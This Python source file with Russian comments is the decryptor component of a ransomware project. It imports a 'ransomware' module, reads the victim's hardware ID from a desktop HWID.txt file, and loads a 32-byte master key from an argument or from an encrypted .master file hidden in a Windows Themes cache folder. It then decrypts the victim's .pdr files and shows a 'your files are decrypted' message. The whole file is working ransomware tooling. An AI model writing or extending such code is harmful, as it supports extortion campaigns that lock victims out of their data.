"""
decrypt.py — расшифровывает файлы .pdr на машине жертвы.
Использование:
    decrypt.exe <master.bin> [--silent]
    decrypt.exe --from-master [--silent]   ← читает .master из Caches
"""
import sys
import os
import time
import ctypes
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from modules.ransomware import decrypt_all
from core.crypto import aes_decrypt

MASTER_FILE = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches" / ".master"

def msgbox(title: str, text: str, style: int = 0x40):
    try:
        ctypes.windll.user32.MessageBoxW(0, text, title, style)
    except Exception:
        pass

def read_hwid_from_desktop() -> str:
    try:
        for name in ("Desktop", "Рабочий стол"):
            desktop = Path.home() / name
            if not desktop.exists():
                continue
            p = desktop / "HWID.txt"
            if p.exists():
                for line in p.read_text(encoding="utf-8", errors="ignore").splitlines():
                    line = line.strip()
                    if line.startswith("HWID:"):
                        return line.split(":", 1)[1].strip()
    except Exception:
        pass
    return "UNKNOWN"

def main():
    silent = "--silent" in sys.argv
    from_master = "--from-master" in sys.argv
    args = [a for a in sys.argv[1:] if not a.startswith("--")]

    hwid = read_hwid_from_desktop()

    if from_master:
        if not MASTER_FILE.exists():
            if not silent:
                msgbox("decrypt", f"HWID: {hwid}\n.master not found:\n{MASTER_FILE}", 0x10)
            sys.exit(1)
        try:
            master = aes_decrypt(MASTER_FILE.read_bytes())
        except Exception as e:
            if not silent:
                msgbox("decrypt", f"HWID: {hwid}\nfailed to decrypt .master:\n{e}", 0x10)
            sys.exit(1)
    else:
        if len(args) < 1:
            if not silent:
                msgbox("decrypt", f"HWID: {hwid}\n\nusage: decrypt.exe <master.bin> [--silent]\n       decrypt.exe --from-master [--silent]")
            sys.exit(1)
        master_path = Path(args[0])
        if not master_path.exists():
            if not silent:
                msgbox("decrypt", f"HWID: {hwid}\nmaster not found:\n{master_path}", 0x10)
            sys.exit(1)
        master = master_path.read_bytes()
        try:
            master_path.unlink(missing_ok=True)
        except Exception:
            pass

    if len(master) != 32:
        if not silent:
            msgbox("decrypt", f"HWID: {hwid}\nbad master length: {len(master)}", 0x10)
        sys.exit(1)

    t0 = time.time()
    n = decrypt_all(master)
    elapsed = time.time() - t0

    if not silent:
        msgbox(
            "Готово",
            f"HWID: {hwid}\n\n"
            f"Твои файлы расшифрованы!\n\n"
            f"Файлов: {n}\n"
            f"Время: {elapsed:.1f} сек",
            0x40,
        )

    sys.exit(0)

if __name__ == "__main__":
    main()
